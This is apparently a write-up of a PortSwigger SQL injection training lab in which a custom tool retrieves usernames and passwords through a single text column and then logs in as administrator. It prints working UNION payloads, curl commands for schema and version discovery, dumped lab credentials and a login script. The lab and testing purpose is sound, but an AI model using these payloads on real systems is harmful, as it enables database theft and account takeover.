# LAB-24 — PortSwigger Web Security Academy, multiple values in a single column

**Target** `https://0a1500f30382c284808894ee00c10086.web-security-academy.net/filter?category=Gifts`
**Lab** "SQL injection UNION attack, retrieving multiple values in a single column"
**Objective** — "The database contains a different table called `users`, with columns called
`username` and `password`. To solve the lab, perform a SQL injection UNION attack that
retrieves all usernames and passwords, and use the information to log in as the
`administrator` user."
Backend: **PostgreSQL 12.22**.
**Transcript** [`../transcripts/LAB-24-portswigger-union-single-column.txt`](../transcripts/LAB-24-portswigger-union-single-column.txt)
**Instance** ephemeral — Academy labs are torn down after a period of inactivity, so the
URL above no longer resolves. Everything below was captured while it was live.

The brief reads almost word for word like [LAB-23](LAB-23.md), and the lab is a different
one: there, both of the query's two columns took a string, so either could have carried the
data. Here **only one can**, and two values have to come back through it.

**No code changed for this lab.** `--union-dump` already concatenated its columns into a
single slot, because that is the only shape that works everywhere — the LAB-23 target
merely never tested it. This lab is the one that does, and the interesting outcome is that
the design held.

## The injection point

Two columns, as in LAB-23, but the type test splits differently:

| request | status | bytes |
| --- | --- | --- |
| `category=Gifts` | 200 | 3970 |
| `category=Gifts'` | 500 | 2519 |
| `category=Gifts' AND 1=1--` | 200 | 4914 |
| `category=Gifts' AND 1=2--` | 200 | 3987 |
| `category=Gifts' ORDER BY 2--` | 200 | 3989 |
| `category=Gifts' ORDER BY 3--` | 500 | 2519 |
| `category=Gifts' UNION SELECT 'a',NULL--` | **500** | 2519 |
| `category=Gifts' UNION SELECT NULL,'a'--` | **200** | 4108 |

Column 1 refuses a string outright. Column 2 is the whole attack surface.

### A note on choosing the category

`Pets` was a category on the LAB-23 instance and is not one here — this instance offers
`Clothing, shoes and accessories`, `Food & Drink`, `Gifts`, `Lifestyle` and `Toys & Games`.
With a value that matches nothing, `AND 1=1` and `AND 1=2` both return the same empty page
(3986 bytes each) and there is no boolean split to detect. `Gifts` matches rows, so the
split is 4914 against 3987.

Worth stating because it is the one manual judgement in this run. The parameter is equally
injectable either way — the `'` still throws a 500, and the UNION probes still work — but a
category that matches nothing makes a boolean-blind target look sterile to detection. The
category list is on the landing page, so this is a lookup rather than a guess.

## The run

```sh
sqlex -u ".../filter?category=Gifts" -b --flush-session -t B --threads 8 -v 2 \
      --union-dump -T users -C 'username,password'
```

Identical to the LAB-23 command. Nothing tells the tool that this target is the harder
variant.

## Result

```
[INFO] query returns 2 columns
[INFO] confirmed by both ramps: UNION SELECT padding = 2, highest in-range ORDER BY ordinal = 2

  [PROBE] col 1  ' UNION SELECT 'EMzJIf',NULL-- wXyW     HTTP 500   2519 bytes  rejected (HTTP 500)
  [PROBE] col 2  ' UNION SELECT NULL,'EMzJIf'-- wXyW     HTTP 200   5051 bytes  visible
[INFO] column 2 carries string data (value 'EMzJIf' rendered in the response)

[INFO] union payload: ' UNION SELECT NULL,'dHuazq'||COALESCE(CAST(username AS TEXT),'')||'GfcotQ'||COALESCE(CAST(password AS TEXT),'')||'dHuazq' FROM users-- wXyW

[INFO] dumping table 'users' (3 rows)

+---------------+----------------------+
| username      | password             |
+---------------+----------------------+
| administrator | 447k3ad1oi0dhkm8g4k1 |
| wiener        | n4v48duv1cswm4kxfdnv |
| carlos        | qgal7feakvtvmx3o4afp |
+---------------+----------------------+
[INFO] 3 rows read through column 2 in a single request

[STATS] 33 requests in 19.3s
```

Column 1 rejected, column 2 selected, both fields concatenated into it, three rows in one
request. Thirty-three requests cold — the same cost as LAB-23, because the harder constraint
costs nothing once the payload was never built on the assumption of two free columns.

### Why it needed no change

The concatenation was written for LAB-23 as the general form, and this lab is the case that
justifies it. Two properties of that payload turn out to be load-bearing here rather than
merely tidy:

- **One slot, not one slot per column.** A payload that put `username` in column 1 and
  `password` in column 2 would be the obvious thing to write and would have worked on
  LAB-23. On this target it is an HTTP 500, and no amount of retrying fixes it — column 1
  is numeric.
- **The text column is chosen, not assumed.** `--union-char` runs first and reports
  `col 1 … rejected (HTTP 500)`. The dump uses the first *visible* column, which here is the
  second one. Hardcoding position 1, or picking the first column that merely parsed, would
  both have failed.

The separator between the two fields is a random token per run, not a fixed character.
That matters more in a single-column dump than a multi-column one: everything arrives as
one string and is split on the way back out, so a separator that could occur inside a
password would silently corrupt the split. A random six-letter token cannot collide with a
value it has never seen, and rows that fail to split into the expected field count are
counted and reported rather than mis-split.

## Ground truth

The type of each position, pinned from both sides — a string and an integer in turn:

```sh
B="https://<instance>.web-security-academy.net"
code() { curl -s -o /dev/null -w '%{http_code}' -G --data-urlencode "category=$1" "$B/filter"; }

code "Gifts' UNION SELECT 'x',NULL--"   # 500   col 1 string
code "Gifts' UNION SELECT 1,NULL--"     # 200   col 1 integer
code "Gifts' UNION SELECT NULL,'x'--"   # 200   col 2 string
code "Gifts' UNION SELECT NULL,1--"     # 500   col 2 integer
```

```
col1 string 500   int 200      <- numeric
col2 string 200   int 500      <- text
```

Exactly one text column, in position 2 — which is what `sqlex` reported.

The credentials, read a second way: one row per UNION row, a different delimiter, no
marker fence.

```sh
curl -s -G --data-urlencode "category=Gifts' UNION SELECT NULL,username||' :: '||password FROM users--" "$B/filter"
```

```
Gifts' UNION SELECT NULL,username||' :: '||password FROM users--   <- the reflected payload
administrator :: 447k3ad1oi0dhkm8g4k1
wiener :: n4v48duv1cswm4kxfdnv
carlos :: qgal7feakvtvmx3o4afp
```

All three pairs match `sqlex` character for character. The first line of that output is
worth pointing at: the application echoes the injected payload back into the page, so a
naive read of the response would have found the payload's own `' :: '` before it found any
data. That is the reason the tool strips its own echo before scanning for the fence.

Schema and identity agree too:

```sh
curl -s -G --data-urlencode "category=Gifts' UNION SELECT NULL,COUNT(*)::text FROM users--" "$B/filter"
# 3

curl -s -G --data-urlencode "category=Gifts' UNION SELECT NULL,string_agg(column_name||'='||data_type,', ') FROM information_schema.columns WHERE table_name='users'--" "$B/filter"
# username=character varying, password=character varying, email=character varying

curl -s -G --data-urlencode "category=Gifts' UNION SELECT NULL,version()--" "$B/filter"
# PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu, ...

curl -s -G --data-urlencode "category=Gifts' UNION SELECT NULL,current_user||' | '||current_schema()||' | '||current_database()--" "$B/filter"
# peter | public | academy_labs
```

## Solving the lab

```sh
CSRF=$(curl -s -c c.txt "$B/login" | grep -oP 'name="csrf" value="\K[^"]+')
curl -s -b c.txt -c c.txt -d "csrf=$CSRF&username=administrator&password=447k3ad1oi0dhkm8g4k1" "$B/login"
curl -s -b c.txt "$B/my-account"
```

```
Your username is: administrator
Congratulations, you solved the lab!
is-solved
```

The instance read `Not solved` before the run. The only thing supplied from outside the
tool is the table and column names, which the brief states.

## The local cross-check

The transcript also runs the local PostgreSQL lab, whose query this repository controls:

```sql
SELECT id,name,category,price FROM products WHERE id = <injection> AND released=true
```

```
  [PROBE] col 1   UNION SELECT 'rxnWKW',NULL,NULL,NULL--   HTTP 200  181 bytes  rejected (false page)
  [PROBE] col 2   UNION SELECT NULL,'rxnWKW',NULL,NULL--   HTTP 200  250 bytes  visible
  [PROBE] col 3   UNION SELECT NULL,NULL,'rxnWKW',NULL--   HTTP 200  250 bytes  visible
  [PROBE] col 4   UNION SELECT NULL,NULL,NULL,'rxnWKW'--   HTTP 200  181 bytes  rejected (false page)
[INFO] columns 2, 3 carry string data
```

Two things this shows that the Academy target cannot. The same PostgreSQL strictness picks
out `name` and `category` and refuses `id` and `price` — the type discrimination is real,
not an artifact of one lab's schema. And this application swallows its SQL errors, so the
refusals arrive as HTTP 200 with an empty result set and are caught by resemblance to the
known-false page rather than by a status code. Same conclusion, different evidence path.

The credentials it returns — `administrator`/`pg_adm1n_k3y`, `carlos`/`montoya`,
`wiener`/`peter` — are the ones [LAB-10](LAB-10.md) extracted blind from the same table, so
the UNION path and the inference path agree on a target where the answer is known in
advance.

## Cost

| Run | Requests | Time |
| --- | --- | --- |
| Cold: detection + count + text column + dump (the run that got the credentials) | 33 | 19.3s |
| Warm session: same dump, detection replayed | 13 | 8.1s |
| Local PostgreSQL, cold, four columns | 43 | 0.8s |

## Report-generator fixes, checked here

The warm run also carries `--report`, which makes it the first live exercise of the two
report fixes made after LAB-23:

- **Evidence is about the target, not the run.** A resumed finding used to report
  `Observed evidence: resumed from session…` — true of the run and useless to a triager.
  Detection-time evidence is now persisted in the session and restored, so the warm run's
  report reads `true/false pair differentiated by Page Ratio; 5 independent arithmetic
  conditions reproduced the split`. Where the finding came from is still shown, on the
  console, on its own line (`Source : replayed from session file`).
- **"Reproduction with sqlex" echoes the real command** instead of reconstructing a
  plausible one from flags, with credential-bearing arguments (`--cookie`, `--oast-token`,
  secret `-H` values, proxy userinfo) redacted.

Both confirmed in the transcript rather than only in unit tests.

## Why this lab is worth having

Every other lab in this directory added something. This one added nothing, and that is the
result: a feature written for the general case met the case it was general *for*, on an
unknown target, and needed no adjustment. The value is negative evidence — the design did
not have a LAB-23-shaped assumption baked into it — and negative evidence is only worth
anything if you go and look.
